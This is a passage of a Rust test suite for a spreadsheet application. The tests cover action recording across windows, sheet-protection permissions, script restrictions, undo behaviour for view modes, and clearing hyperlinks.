    let macros_b = s.execute_in(crate::Target::Window(w_b), "macro.list", json!({})).unwrap();
    assert!(macros_b.to_string().contains("On B"), "B's macro recording captured the edit: {macros_b}");
    let saved = s.execute("automate.recordActions", json!({"stop": true, "name": "A script"})).unwrap();
    let formula = s.doc().unwrap().wb.names.iter().find(|n| n.name == "_sc_scripts").expect("A script").formula.clone();
    assert!(!formula.contains("B only"), "B's targeted edit is not in A's Automate script: {formula} (steps {})", saved["steps"]);
}

/// A targeted command that switches windows restores the recording window's context in the
/// journal, so later replay in the recording window acts on the same sheet and selection.
#[test]
fn targeted_window_activation_restores_recording_window_context() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "first"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "second"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute_in(crate::Target::Window(second), "window.activate", json!({"window": second})).unwrap();
    let before_reads = s.journal.len();
    for _ in 0..20 {
        s.execute_in(crate::Target::Window(second), "cell.get", json!({"cell": "A1"})).unwrap();
    }
    assert_eq!(s.journal.len(), before_reads, "read-only targeted calls add no restoration context");
    s.execute("edit.clearContents", json!({})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "Targeted restore"})).unwrap();
    // Replaying from the recording window's A1 must clear A1, not the temporary B2 selection.
    s.execute("cell.set", json!({"cell": "A1", "input": "again"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "two"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("automate.runScript", json!({"name": "Targeted restore"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty, "replay clears the recording window's A1");
    assert_eq!(v(&s, "B2"), Value::text("two"), "the temporary B2 is untouched");
}

/// The restoration context of a targeted window activation survives the journal trimming during
/// the targeted call: the guard's start is an absolute position, not a length that shifts.
#[test]
fn targeted_window_context_survives_a_journal_trim() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "first"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "second"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    // One below the cap, so Record Actions' own journal entry fills it and the targeted call's
    // first context entry drops the oldest half.
    while s.journal.len() < crate::JOURNAL_MAX_ENTRIES - 1 {
        s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    }
    s.execute("automate.recordActions", json!({})).unwrap();
    assert_eq!(s.journal.len(), crate::JOURNAL_MAX_ENTRIES, "the recording marker fills the journal without trimming");
    let before = s.journal.len();
    s.execute_in(crate::Target::Window(second), "window.activate", json!({"window": second})).unwrap();
    assert!(s.journal.len() < before, "the targeted call's journal entries made the journal trim");
    s.execute("edit.clearContents", json!({})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "Trimmed restore"})).unwrap();
    // Replaying from the recording window's A1 must clear A1, not the temporary B2 selection.
    s.execute("cell.set", json!({"cell": "A1", "input": "again"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "two"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("automate.runScript", json!({"name": "Trimmed restore"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty, "replay clears the recording window's A1 after the trim");
    assert_eq!(v(&s, "B2"), Value::text("two"), "the temporary B2 is untouched after the trim");
}

/// The synthetic context of a window activation keeps the selection's anchor: a replayed
/// Shift-extension then moves the same edge as the live recording instead of growing the area.
#[test]
fn recording_context_preserves_the_selection_anchor() {
    let mut s = s();
    for (cell, input) in [("A2", "a"), ("B2", "b"), ("C2", "c")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    // In the second window select B2 and extend left: A2:B2 with B2 as the anchor.
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("selection.move", json!({"dc": -1, "extend": true})).unwrap();
    let extended = s.doc().unwrap().selection.clone();
    assert_eq!((extended.a1().as_str(), extended.anchor.a1().as_str()), ("A2:B2", "B2"));
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "D4"})).unwrap();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    // From anchor B2, extending right shrinks the selection to B2; clearing removes only B2.
    s.execute("selection.move", json!({"dc": 1, "extend": true})).unwrap();
    assert_eq!(s.doc().unwrap().selection.a1(), "B2");
    s.execute("edit.clearContents", json!({})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "Anchor"})).unwrap();
    for (cell, input) in [("A2", "a"), ("B2", "b"), ("C2", "c")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("automate.runScript", json!({"name": "Anchor"})).unwrap();
    assert_eq!(v(&s, "A2"), Value::text("a"), "replay keeps A2");
    assert_eq!(v(&s, "B2"), Value::Empty, "replay clears B2");
    assert_eq!(v(&s, "C2"), Value::text("c"), "replay keeps C2");
}

/// A debugger step that switches windows must not leave synthetic recording context behind when
/// the run is discarded; recording then continues at the original selection.
#[test]
fn discarded_debugger_window_switch_leaves_no_recording_context() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "one"})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "two"})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("selection.set", json!({"cell": "B2"})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute(
        "macro.save",
        json!({"name": "Switch", "steps": [
        {"command": "view.switchWindows", "params": {"window": second}},
        {"command": "cell.get", "params": {"cell": "A1"}}
    ], "output": {"onConflict": "overwrite"}}),
    )
    .unwrap();
    s.execute("automate.recordActions", json!({})).unwrap();
    let start = s.journal.len();
    s.execute("macro.debug", json!({"name": "Switch"})).unwrap();
    s.execute("macro.debug", json!({"action": "step"})).unwrap();
    let stopped = s.execute("macro.debug", json!({"action": "stop", "keep": false})).unwrap();
    assert_eq!(stopped["kept"], false);
    assert!(
        !s.journal.iter().skip(start).any(|(id, p)| id == "selection.set" && p["range"] == "B2"),
        "a discarded step leaves no B2 context: {:?}",
        &s.journal[start..]
    );
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("selection.set", json!({"cell": "A1"})).unwrap();
    s.execute("edit.clearContents", json!({})).unwrap();
    s.execute("automate.recordActions", json!({"stop": true, "name": "After debug"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "again"})).unwrap();
    s.execute("automate.runScript", json!({"name": "After debug"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty, "replay clears A1");
    assert_eq!(v(&s, "B2"), Value::text("two"), "B2 stays");
}

/// Synthetic window context from a command nested inside another journaled command (such as a
/// debugger step) is not added to the recording journal.
#[test]
fn nested_journal_context_is_not_appended_while_recording() {
    let mut s = s();
    s.execute("automate.recordActions", json!({})).unwrap();
    let before = s.journal.len();
    s.journal_nesting = 2;
    s.journal_recording_context();
    s.journal_nesting = 0;
    assert_eq!(s.journal.len(), before, "nested context is not journaled");
    s.journal_recording_context();
    assert!(s.journal.len() > before, "top-level context is journaled");
    s.execute("automate.recordActions", json!({"stop": true, "name": "Context"})).unwrap();
}

/// Same-workbook window activation stays available during Record Actions; the saved script drops
/// the unreplayable window command and records the sheet it showed instead.
#[test]
fn recording_allows_same_workbook_window_activation() {
    let mut s = s();
    s.execute("home.insertSheet", json!({})).unwrap();
    let first = s.active_window().unwrap();
    let second = s.execute("view.newWindow", json!({})).unwrap()["window"].as_u64().unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("automate.recordActions", json!({})).unwrap();
    s.execute("window.activate", json!({"window": first})).unwrap();
    assert_eq!(s.active_window(), Some(first), "same-workbook window activation is allowed");
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0);
    let saved = s.execute("automate.recordActions", json!({"stop": true, "name": "Switch"})).unwrap();
    assert_eq!(saved["steps"], json!(2), "{saved}");
    let formula = s.doc().unwrap().wb.names.iter().find(|n| n.name == "_sc_scripts").expect("scripts stash").formula.clone();
    assert!(formula.contains("sheet.activate"), "{formula}");
    assert!(formula.contains("selection.set"), "{formula}");
    assert!(!formula.contains("window.activate"), "{formula}");
    s.execute("window.activate", json!({"window": second})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 1})).unwrap();
    s.execute("automate.runScript", json!({"name": "Switch"})).unwrap();
    assert_eq!(s.doc().unwrap().wb.active_sheet(), 0, "the script replays the sheet the recording showed");
}

#[test]
fn open_replaces_an_untouched_blank_workbook_and_its_windows() {
    let mut s = s();
    s.execute("view.newWindow", json!({})).unwrap();
    let path = std::env::temp_dir().join(format!("gridcraft-open-blank-{}.csv", std::process::id()));
    std::fs::write(&path, "a,b\n1,2\n").unwrap();
    s.execute("file.open", json!({"path": path})).unwrap();
    let _ = std::fs::remove_file(&path);
    assert_eq!(s.documents().len(), 1);
    assert_eq!(s.windows().len(), 1, "the blank workbook's windows closed with it");
    assert_eq!(s.windows()[0].doc_uid, s.doc().unwrap().uid);
}

#[test]
fn format_cells_permission_on_a_protected_sheet_cannot_unlock_cells() {
    // Formatting may be allowed on a protected sheet; the permission can't serve as a key to
    // content edits, so the format cells may not drop a cell's `locked` flag.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B2", "input": "hi"})).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.fontName", json!({"name": "Arial"})).unwrap();
    let err = s.execute("home.lockCell", json!({"range": "B2", "on": false})).expect_err("unlock through formatting");
    assert!(err.to_string().contains("protected"), "{err}");
    assert!(s.execute("cell.set", json!({"cell": "B2", "input": "x"})).is_err(), "B2 stays locked");
    // The same calls run once the sheet is unprotected.
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("home.lockCell", json!({"range": "B2", "on": false})).unwrap();
    s.execute("cell.set", json!({"cell": "B2", "input": "x"})).unwrap();
    assert_eq!(v(&s, "B2"), Value::text("x"));
}

#[test]
fn conditional_formats_cannot_change_when_a_protected_sheet_disallows_formatting() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "B1", "input": "8"})).unwrap();
    let rule = |op: &str| json!({"range": "B1", "rule": {"type": "cellIs", "operator": op, "value": 4, "preset": "lightRedFill"}});
    s.execute("home.conditionalFormat", rule("greater")).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": false})).unwrap();
    let count = |s: &Session| s.doc().unwrap().wb.sheets[0].cond_formats.len();
    for (cmd, params) in [
        ("home.manageRules", json!({"delete": 0})),
        ("home.manageRules", json!({"moveUp": 0})),
        ("home.conditionalFormat", rule("less")),
        ("home.clearRules", json!({"sheet": true})),
    ] {
        let err = s.execute(cmd, params).expect_err(cmd);
        assert!(err.to_string().contains("protected"), "{cmd}: {err}");
        assert_eq!(count(&s), 1, "{cmd} left the rules alone");
    }
    // Listing the rules still works, and with Format cells allowed the rules can change.
    s.execute("home.manageRules", json!({})).unwrap();
    s.execute("review.unprotectSheet", json!({})).unwrap();
    s.execute("review.protectSheet", json!({"formatCells": true})).unwrap();
    s.execute("home.conditionalFormat", rule("less")).unwrap();
    assert_eq!(count(&s), 2);
    s.execute("home.manageRules", json!({"delete": 0})).unwrap();
    assert_eq!(count(&s), 1);
}

#[test]
fn move_columns_checks_the_protection_of_the_named_sheet() {
    // The move's protection checks must authorize the sheet it modifies, not whichever sheet
    // happens to be active while the command names another one.
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "P"})).unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    let err = s.execute("sheet.moveColumns", json!({"sheet": "P", "cols": "B:C", "before": 4})).expect_err("moving columns on a protected sheet");
    assert!(err.to_string().contains("protected"), "{err}");
    let pv: Vec<Value> = {
        let d = s.doc().unwrap();
        let sh = &d.wb.sheets[d.wb.sheet_index("P").unwrap()];
        (0..4).map(|c| sh.value(CellRef::new(0, c as u32))).collect()
    };
    assert_eq!(pv, vec![Value::number(1.0), Value::number(2.0), Value::number(3.0), Value::number(4.0)]);
    // The active, unprotected sheet moves fine.
    s.execute("range.setValues", json!({"range": "A1", "values": [["A", "B", "C", "D"]]})).unwrap();
    s.execute("sheet.moveColumns", json!({"cols": "B:B", "before": 4})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("A"));
}

#[test]
fn move_columns_checks_the_protection_of_a_sheet_named_by_its_range() {
    // A `Sheet!` range or cell picks the sheet the move modifies; the protection checks must
    // authorize that sheet too, not the active one.
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "P"})).unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [[1, 2, 3, 4]]})).unwrap();
    s.execute("review.protectSheet", json!({})).unwrap();
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    for key in ["range", "cell"] {
        let err = s.execute("sheet.moveColumns", json!({key: "P!A1", "cols": "B:C", "before": 4})).expect_err("moving columns on a protected sheet");
        assert!(err.to_string().contains("protected"), "{err}");
    }
    let d = s.doc().unwrap();
    let sh = &d.wb.sheets[d.wb.sheet_index("P").unwrap()];
    let pv: Vec<Value> = (0..4).map(|c| sh.value(CellRef::new(0, c))).collect();
    assert_eq!(pv, vec![Value::number(1.0), Value::number(2.0), Value::number(3.0), Value::number(4.0)]);
}

#[test]
fn sorting_cannot_unlock_a_locked_cell_by_moving_equal_content_onto_it() {
    // An unlocked 2 sorted onto a locked 2 leaves the content as it was, but would make the cell
    // editable; the sort is refused instead.
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [[2], [2], [1]]})).unwrap();
    s.execute("home.lockCell", json!({"range": "A1", "on": false})).unwrap();
    s.execute("home.lockCell", json!({"range": "A3", "on": false})).unwrap();
    s.execute("review.protectSheet", json!({"sort": true})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let err =
        s.execute("data.sort", json!({"range": "A1:A3", "header": false, "keys": [{"column": "A", "order": "asc"}]})).expect_err("sort unlocking A2");
    assert!(err.to_string().contains("protected sheet"), "{err}");
    assert_eq!(*s.doc().unwrap().wb, *before);
    assert!(s.execute("cell.set", json!({"cell": "A2", "input": "9"})).is_err(), "A2 stays locked");
}

#[test]
fn a_script_cannot_switch_windows() {
    // Stored scripts are scoped to their workbook: a step that activates another window would
    // point every later step at another open document, so it is refused before any step runs.
    let mut s = s();
    s.execute("automate.newScript", json!({"name": "t", "commands": [{"command": "window.activate", "params": {"index": 0}}]})).unwrap();
    s.execute("automate.trustScripts", json!({"trusted": true})).unwrap();
    let err = s.execute("automate.runScript", json!({"name": "t"})).expect_err("script switching windows");
    assert!(err.to_string().contains("window.activate"), "{err}");
    s.execute("automate.newScript", json!({"name": "sw", "commands": [{"command": "view.switchWindows", "params": {"doc": 1}}]})).unwrap();
    let err = s.execute("automate.runScript", json!({"name": "sw"})).expect_err("script switching windows from the View tab");
    assert!(err.to_string().contains("view.switchWindows"), "{err}");
    // A benign script runs.
    s.execute("automate.newScript", json!({"name": "ok", "commands": [{"command": "cell.set", "params": {"cell": "A1", "input": "=1+1"}}]})).unwrap();
    s.execute("automate.runScript", json!({"name": "ok"})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(2.0));
}

mod chart_data;
mod controls;
mod equation;
mod json_golden;
mod macros;
mod manual_mode;
mod name_forms;
mod name_recalc;
mod name_trees;
mod objects;
mod python_cells;
mod python_commands;
mod python_files;

#[test]
fn text_to_columns_keeps_a_mid_field_quote() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "'5\" pipe,abc"})).unwrap();
    s.execute("data.textToColumns", json!({"range": "A1", "delimiters": [","]})).unwrap();
    assert_eq!(v(&s, "A1"), Value::text("5\" pipe"));
    assert_eq!(v(&s, "B1"), Value::text("abc"));
}

mod seams;

#[test]
fn a_saved_workbook_keeps_its_values_until_an_edit_reaches_them() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "2"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=A1*2"})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=10"})).unwrap();
    let mut wb = (*s.doc().unwrap().wb).clone();
    // The values a file would have saved, not the ones the formulas give.
    for (a, n) in [("B1", 99.0), ("C1", 7.0)] {
        let sheet = std::sync::Arc::make_mut(&mut wb.sheets[0]);
        let c = CellRef::parse(a).unwrap();
        let mut cell = sheet.cells.get(c).unwrap().clone();
        cell.value = Value::Number(n);
        sheet.set_cell(c, cell);
    }
    let mut saved = Session::new();
    saved.add_document(crate::DocState::from_saved(wb, None, "saved".into(), crate::Trust::FromFile));
    assert_eq!(v(&saved, "B1"), Value::Number(99.0));
    saved.execute("cell.set", json!({"cell": "A1", "input": "3"})).unwrap();
    assert_eq!(v(&saved, "B1"), Value::Number(6.0));
    assert_eq!(v(&saved, "C1"), Value::Number(7.0));
}

/// A per-test unique suffix for temp dir names.
#[cfg(not(target_arch = "wasm32"))]
fn unique_nonce() -> u64 {
    static N: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    N.fetch_add(1, std::sync::atomic::Ordering::Relaxed)
}

/// Protect Sheet's Delete Rows and Delete Columns delete a line only when every cell in it is
/// unlocked, as Excel does ("You are trying to delete a row that contains a locked cell"). The
/// line-level check read a line without a format of its own as carrying the default style, which
/// is locked, so every delete was refused however the permission was set; a cell the sheet does
/// not store is judged by the format it shows, its row's, then its column's, then the default.
#[test]
fn a_protected_sheet_deletes_blank_lines_when_the_normal_style_is_unlocked() {
    // A file whose Normal style is unlocked leaves every unformatted cell unlocked, stored or not.
    let mut sess = s();
    sess.execute("review.protectSheet", json!({})).unwrap();
    {
        let d = sess.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        let mut normal = wb.styles.get(gridcraft_model::StyleId::DEFAULT).clone();
        normal.protection.locked = false;
        wb.styles = gridcraft_model::StyleTable::with_default(normal);
        // The sheet must be protected, or the deletes below would pass without checking anything.
        let p = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()).expect("review.protectSheet protected sheet 0");
        p.delete_rows = true;
        p.delete_columns = true;
        d.wb = std::sync::Arc::new(wb);
    }
    sess.execute("selection.set", json!({"range": "A7:A7"})).unwrap();
    assert!(sess.execute("home.deleteRows", json!({})).is_ok(), "a blank row of unlocked default cells");
    sess.execute("selection.set", json!({"range": "F1:F1"})).unwrap();
    assert!(sess.execute("home.deleteColumns", json!({})).is_ok(), "a blank column of unlocked default cells");
}

#[test]
fn a_protected_sheet_deletes_lines_when_it_says_so() {
    fn grant(sess: &mut Session) {
        let d = sess.doc_mut().unwrap();
        let mut wb = (*d.wb).clone();
        if let Some(p) = wb.sheet_mut(0).and_then(|sh| sh.protection.as_mut()) {
            p.delete_rows = true;
            p.delete_columns = true;
        }
        d.wb = std::sync::Arc::new(wb);
    }
    // Values in A1:A3, the given ranges unlocked (or locked again) in order, then protected.
    let book = |locks: &[(&str, bool)], granted: bool| {
        let mut sess = s();
        for (c, v) in [("A1", "1"), ("A2", "2"), ("A3", "3")] {
            sess.execute("cell.set", json!({"cell": c, "input": v})).unwrap();
        }
        for (range, on) in locks {
            sess.execute("home.lockCell", json!({"range": range, "on": on})).unwrap();
        }
        sess.execute("review.protectSheet", json!({})).unwrap();
        if granted {
            grant(&mut sess);
        }
        sess
    };
    let delete = |sess: &mut Session, what: &str, at: &str| {
        sess.execute("selection.set", json!({"range": format!("{at}:{at}")})).unwrap();
        sess.execute(what, json!({})).is_ok()
    };
    let (rows, cols) = ("home.deleteRows", "home.deleteColumns");
    const SHEET: &str = "A1:XFD1048576";

    // Granted, over whole rows the user unlocked: the row goes, and the rows below move up.
    let mut sess = book(&[("A1:XFD10", false)], true);
    assert!(delete(&mut sess, rows, "A1"), "an unlocked row is deleted");
    assert_eq!((v(&sess, "A1"), v(&sess, "A2")), (Value::Number(2.0), Value::Number(3.0)));
    // Its columns still have locked cells below row 10, so a column is not deleted.
    assert!(!delete(&mut sess, cols, "A1"), "a column with locked cells stays");

    // Granted, over a whole column the user unlocked: the column goes.
    let mut sess = book(&[("A1:A1048576", false)], true);
    assert!(delete(&mut sess, cols, "A1"), "an unlocked column is deleted");
    assert_eq!(v(&sess, "A1"), Value::Empty);

    // Granted, with the whole sheet unlocked: blank lines go too, judged by their columns' format.
    let mut sess = book(&[(SHEET, false)], true);
    assert!(delete(&mut sess, rows, "A7"), "a blank row under unlocked columns");
    assert!(delete(&mut sess, cols, "F1"), "a blank unlocked column");

    // Not granted: refused, and the rows stay.
    let mut sess = book(&[(SHEET, false)], false);
    assert!(!delete(&mut sess, rows, "A1"), "Delete rows is off");
    assert!(!delete(&mut sess, cols, "A1"), "Delete columns is off");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, but only a block of cells is unlocked: the rest of each line is locked by default,
    // so neither its rows nor its columns are deleted.
    let mut sess = book(&[("A1:D10", false)], true);
    assert!(!delete(&mut sess, rows, "A1"), "E1 onwards are locked");
    assert!(!delete(&mut sess, cols, "A1"), "A11 onwards are locked");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, nothing unlocked: a blank line is locked by the default like any other, and a line
    // with a locked value in it is refused by that cell.
    let mut sess = book(&[], true);
    assert!(!delete(&mut sess, rows, "A7"), "a blank row of default cells is locked");
    assert!(!delete(&mut sess, cols, "F1"), "a blank column of default cells is locked");
    assert!(!delete(&mut sess, rows, "A1"), "locked cells are not deleted");
    assert_eq!(v(&sess, "A1"), Value::Number(1.0));

    // Granted, the sheet unlocked but row 5 locked again by a format of its own: row 5 is refused,
    // and so is every column, since row 5's format comes before a column's in each cell it crosses.
    // The format has to go on before the sheet is protected, since changing a format on a
    // protected sheet is itself refused.
    let mut sess = book(&[(SHEET, false), ("A5:XFD5", true)], true);
    assert!(!delete(&mut sess, rows, "A5"), "a locked row format refuses");
    assert!(!delete(&mut sess, cols, "B1"), "B5 is locked by its row");
    assert!(delete(&mut sess, rows, "A6"), "the rows beside it are not");

    // An unprotected sheet is untouched by any of this.
    let mut sess = s();
    sess.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    sess.execute("home.deleteRows", json!({})).unwrap();
}

/// Normal, Page Layout and Page Break Preview are not undo steps (as in Excel), so undoing or
/// redoing an edit keeps each sheet in the view it is in now, instead of putting back the view
/// of the snapshot it swaps in. Found through the command-sequence fuzz (seed 177).
#[test]
fn undo_and_redo_keep_each_sheets_view() {
    use gridcraft_model::SheetViewMode;
    let view = |s: &Session, i: usize| s.doc().unwrap().wb.sheet(i).unwrap().view;
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Empty);
    assert_eq!(view(&s, 0), SheetViewMode::PageBreakPreview, "undo leaves the view alone");
    s.execute("view.pageLayout", json!({})).unwrap();
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(v(&s, "A1"), Value::Number(1.0));
    assert_eq!(view(&s, 0), SheetViewMode::PageLayout, "redo leaves the view alone");

    // Undoing a rename: the sheet is found at its position under the restored name.
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Renamed"})).unwrap();
    s.execute("view.normal", json!({})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_ne!(s.doc().unwrap().wb.sheet(0).unwrap().name, "Renamed");
    assert_eq!(view(&s, 0), SheetViewMode::Normal);

    // Undoing a new sheet: the other sheets keep theirs.
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Extra"})).unwrap();
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(s.doc().unwrap().wb.sheets.len(), 1);
    assert_eq!(view(&s, 0), SheetViewMode::PageBreakPreview);
}

#[test]
fn a_multi_step_undo_keeps_views_through_each_step() {
    // A rename and a new sheet undone in one call: neither the name nor the sheet count matches
    // between the first and last workbook, so the view is carried step by step.
    let mut s = s();
    let first = s.doc().unwrap().wb.sheet(0).unwrap().name.clone();
    s.execute("sheet.rename", json!({"sheet": 0, "name": "Renamed"})).unwrap();
    s.execute("view.pageBreakPreview", json!({"sheet": 0})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Extra"})).unwrap();
    s.execute("edit.undo", json!({"steps": 2})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.sheets.len(), 1);
    assert_eq!(d.wb.sheet(0).unwrap().name, first);
    assert_eq!(d.wb.sheet(0).unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
    s.execute("edit.redo", json!({"steps": 2})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!((d.wb.sheets.len(), d.wb.sheet(0).unwrap().name.as_str()), (2, "Renamed"));
    assert_eq!(d.wb.sheet(0).unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
}

#[test]
fn a_view_kept_through_redo_doesnt_make_the_saved_workbook_dirty() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "1"})).unwrap();
    {
        let d = s.doc_mut().unwrap();
        d.saved = d.wb.clone();
    }
    s.execute("edit.undo", json!({})).unwrap();
    s.execute("view.pageBreakPreview", json!({})).unwrap();
    s.execute("edit.redo", json!({})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.active().unwrap().view, gridcraft_model::SheetViewMode::PageBreakPreview);
    assert!(!d.is_dirty(), "back at the saved edits, the view alone isn't a change");
}

#[test]
fn workbook_display_options_are_commands() {
    // #3101: Show sheet tabs / horizontal / vertical scroll bar, toggling without `on`, saved with
    // the workbook and undoable.
    let mut s = Session::new();
    s.new_workbook();
    let view = |s: &Session| s.doc().unwrap().wb.view;
    assert_eq!(s.execute("view.showSheetTabs", json!({})).unwrap()["on"], json!(false));
    assert_eq!(s.execute("view.showHorizontalScrollBar", json!({"on": false})).unwrap()["on"], json!(false));
    assert_eq!(s.execute("view.showVerticalScrollBar", json!({"on": false})).unwrap()["on"], json!(false));
    let v = view(&s);
    assert!(!v.show_sheet_tabs && !v.show_horizontal_scroll && !v.show_vertical_scroll);
    let (back, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap()).unwrap();
    assert_eq!(back.view, v, "saved with the workbook");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(view(&s).show_vertical_scroll);
    assert_eq!(s.execute("view.showSheetTabs", json!({})).unwrap()["on"], json!(true), "toggles back");
}

/// A link from a file can sit on a cell with nothing stored in it, past the used range (or on a
/// sheet with no cells at all). Clear Hyperlinks, and Remove Hyperlink in the cell menu, must
/// still remove it.
#[test]
fn clear_hyperlinks_removes_links_on_cells_with_nothing_stored() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true, auto_pasted: false };
    let (a1, c5) = (CellRef::parse("A1").unwrap(), CellRef::parse("C5").unwrap());
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().hyperlinks.insert(c5, link());
    s.execute("edit.clearHyperlinks", json!({"range": "C5"})).unwrap();
    assert!(!s.doc().unwrap().wb.active().unwrap().hyperlinks.contains_key(&c5), "the link past the used range is removed");

    // No cells at all.
    s.execute("edit.clearAll", json!({"range": "A1"})).unwrap();
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).sheet_mut(0).unwrap().hyperlinks.insert(a1, link());
    s.execute("edit.clearHyperlinks", json!({"range": "A1"})).unwrap();
    assert!(!s.doc().unwrap().wb.active().unwrap().hyperlinks.contains_key(&a1), "the link on an empty sheet is removed");
}

/// Notes and links aren't cell contents, so the cell comparison that guards a protected sheet
/// doesn't see them go: Clear Hyperlinks and Clear Comments refuse locked cells themselves,
/// stored or not.
#[test]
fn clearing_links_and_notes_respects_sheet_protection() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "x"})).unwrap();
    let link = || gridcraft_model::Hyperlink { target: "https://example.com".into(), tooltip: None, external: true, auto_pasted: false };
